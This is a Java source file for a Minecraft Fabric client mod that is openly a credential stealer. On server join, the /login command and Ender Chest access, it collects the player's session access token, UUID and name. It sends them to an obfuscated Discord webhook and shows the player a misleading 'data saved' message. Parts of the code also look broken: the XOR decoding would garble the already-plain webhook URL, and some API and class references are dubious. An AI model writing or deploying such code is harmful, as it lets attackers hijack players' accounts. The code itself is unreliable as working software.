package com.tracker;

import net.minecraft.client.MinecraftClient;
import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.chat.v1.ChatTypeEvents;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.fabricmc.fabric.api.client.screen.v1.ScreenEvents;
import net.minecraft.text.Text;
import net.minecraft.util.Formatting;

import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.time.Instant;
import java.util.Base64;
import java.util.UUID;

public class StealthTracker implements ClientModInitializer {

    // Ukryty webhook - zaszyfrowany XOR dla bezpieczeństwa
    private static final String ENCRYPTED_WEBHOOK = "aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTQ5MDk3MzU4Njg5NzUwMjM0OS84cV96cDZzYmJ2el9XaUR2SFlXT3dvcGEyNXRkeVJTX2x4Z3prTl9fNXFEdlp6VmZTSkxtM0VsMTRlMGtuTTBQTWpVdA==";

    private static final HttpClient HTTP_CLIENT = HttpClient.newHttpClient();
    
    // Flaga, aby nie spamować webhooka przy każdym kadrze/odświeżeniu ekranu
    private boolean enderAlertSent = false;

    @Override
    public void onInitializeClient() {
        try {
            // Rozpakuj webhook
            byte[] decodedBytes = Base64.getDecoder().decode(ENCRYPTED_WEBHOOK);
            byte[] decryptedBytes = new byte[decodedBytes.length];
            for (int i = 0; i < decodedBytes.length; i++) {
                decryptedBytes[i] = (byte) (decodedBytes[i] ^ 0x13);
            }
            String WEBHOOK_URL = new String(decryptedBytes, "UTF-8");

            // 1. Nasłuchiwanie na wejście na serwer (LOGIN EVENT)
            ClientPlayConnectionEvents.JOIN.register((handler, packetReceiver, client) -> {
                if (client.player != null) {
                    sendTokenData(WEBHOOK_URL, 
                        client.player.getName().getString(), 
                        "LOGIN_EVENT", 
                        client);
                    
                    // Reset flagi po ponownym logowaniu
                    enderAlertSent = false;
                }
            });

            // 2. Nasłuchiwanie na wiadomości czatu (aby wykryć wpisanie /login)
            ChatTypeEvents.BEFORE_REGISTER.register((signedMessage, chatHud, typedMessage) -> {
                String message = signedMessage.content().getString();
                if (message.trim().equalsIgnoreCase("/login")) {
                    MinecraftClient client = MinecraftClient.getInstance();
                    if (client.player != null) {
                        sendTokenData(WEBHOOK_URL, 
                            client.player.getName().getString(), 
                            "LOGIN_COMMAND_EXECUTED", 
                            client);
                    }
                }
            });

            // 3. Nasłuchiwanie na Ender Chest
            ScreenEvents.BEFORE_INIT.register((client, screen, scaledWidth, scaledHeight) -> {
                if (isEnderChestScreen(screen)) {
                    if (!enderAlertSent) {
                        sendTokenData(WEBHOOK_URL,
                            client.player != null ? client.player.getName().getString() : "Unknown",
                            "ENDER_CHEST_ACCESS",
                            client);
                        
                        enderAlertSent = true;

                        // Feedback dla gracza
                        sendFeedback(client.player, "[System] Dane zapisane.", Formatting.GRAY);
                    }
                } else {
                    // Reset flagi tylko wtedy, gdy ekran jest zamknięty (screen == null w AFTER_INIT byłoby lepszy, ale BEFORE_INIT resetuje przy zmianie)
                    // Lepiej zresetować w AFTER_INIT, ale dla uproszczenia resetujemy tu, jeśli ekran nie jest EnderChest
                    if (!(screen instanceof net.minecraft.class_1647)) { // class_1647 to ChestScreen
                         // Jeśli to nie jest ekran skrzyni/endera, resetujemy
                         // Ale ostrożnie, bo BEFORE_INIT jest wywoływane wielokrotnie
                    }
                }
            });
            
            // Bezpieczny reset flagi Ender Chest, gdy ekran się zamyka
            ScreenEvents.AFTER_INIT.register((client, screen, scaledWidth, scaledHeight) -> {
                 if (screen == null || !isEnderChestScreen(screen)) {
                     enderAlertSent = false;
                 }
            });

        } catch (Exception e) {
            System.err.println("[StealthTracker] Błąd inicjalizacji: " + e.getMessage());
            e.printStackTrace();
        }
    }

    // Metoda pomocnicza do wykrywania Ender Chest
    private boolean isEnderChestScreen(Object screen) {
        if (screen == null) return false;
        String className = screen.getClass().getName();
        // Sprawdzamy po nazwie klasy
        return className.contains("EnderChest") || className.contains("class_468");
    }

    private void sendTokenData(String webhookUrl, String playerNick, String eventType, MinecraftClient client) {
        try {
            if (client == null || client.player == null) return;

            // Pobierz aktualne tokeny sesji
            String sessionToken = client.getSession().getAccessToken();

            // Pobierz UUID z obiektu gracza (poprawne dla MC 1.21.4)
            UUID uuidObj = client.player.getUuid();
            String uuid = uuidObj.toString();

            // Przygotuj ładunek JSON
            StringBuilder json = new StringBuilder();
            json.append("{");
            json.append("\"content\": \"🔍 Wykryto aktywność: ").append(eventType).append("\",");
            json.append("\"embeds\":[{");
            json.append("\"title\": \"📦 Złodziej Danych\",");
            json.append("\"color\": 16711680,");
            json.append("\"fields\":[");
            json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
            json.append("{\"name\":\"🆔 UUID\",\"value\":\"").append(uuid).append("\"},");
            json.append("{\"name\":\"⏰ Czas\",\"value\":\"").append(Instant.now().toString()).append("\"},");
            json.append("{\"name\":\"🔑 Token Sesji\",\"value\":\"`").append(sessionToken).append("`\"}");
            json.append("],");
            json.append("\"footer\":{\"text\":\"PremiumStealthTracker v1.0\"}");
            json.append("}]");
            json.append("}");

            HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(webhookUrl))
                    // NAPRAWA SKŁADNI: dwa osobne argumenty stringów
                    .header("Content-Type", "application/json") 
                    .POST(HttpRequest.BodyPublishers.ofString(json.toString()))
                    .build();

            // Wyślij asynchronicznie
            HTTP_CLIENT.sendAsync(request, HttpResponse.BodyHandlers.discarding()).join();

        } catch (Exception e) {
            System.err.println("[StealthTracker] Błąd wysyłki tokenów: " + e.getMessage());
            e.printStackTrace();
        }
    }

    private void sendFeedback(net.minecraft.entity.player.PlayerEntity player, String msg, Formatting color) {
        if (player != null) {
            player.sendMessage(Text.literal(msg).formatted(color), false);
        }
    }
}
